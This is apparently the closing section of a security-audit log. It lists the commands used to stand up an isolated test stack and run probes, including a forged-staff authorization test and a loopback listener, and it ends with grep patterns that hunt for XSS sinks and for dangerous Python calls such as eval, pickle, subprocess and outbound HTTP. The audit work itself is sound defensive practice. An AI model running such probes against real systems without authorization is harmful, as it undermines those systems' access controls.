git rev-parse HEAD 'audit-baseline-2026-11-21^{commit}'; git diff --stat audit-baseline-2026-11-21 HEAD -- backend tests
docker compose -p socra-audit -f docker-compose.yml -f docker-compose.audit.yml -f docker-compose.audit-mock.yml --profile e2e up -d --build db redis backend fake-llm   # then: up -d worker (audit_seed waits for it)
docker compose ... exec -T backend python manage.py seed_registry --file /tests/e2e/fake_registry.json ; ... audit_seed
docker compose ... exec -T backend sh -c 'for k in <provider key and tracing variable names>; do printenv $k ...; done'   # names only, "set=no" for all
backend/.venv/bin/python -I docs/audit/2026-11-21/B3f/p1_contract.py | p3_erasure.py b | p5_staff_actions.py c | p6_csv.py | p7_assignment_throttle.py
docker compose ... exec -T backend python manage.py shell -v 0 < p2_forged_staff_inprocess.py   # placeholder key, in this process only
docker compose ... exec -d backend python /tmp/p4_listener.py   # loopback listener inside the container; then p4 inline script
grep -rn "dangerouslySetInnerHTML|innerHTML" frontend/components/console frontend/lib/console* frontend/app/console
grep -rn ".raw(|.extra(|cursor()|eval(|exec(|pickle|subprocess|mark_safe|requests.|httpx|urlopen" backend/console
```

No secret value was read, printed or copied (the fake key `fake` is the only credential string that appears). No `LLM_TRACING`, `LANGSMITH_*` or `LANGFUSE_*` was set; no request left this machine. The listener, the throwaway learners and their data live only in the audit stack, which is removed at the end of the run.
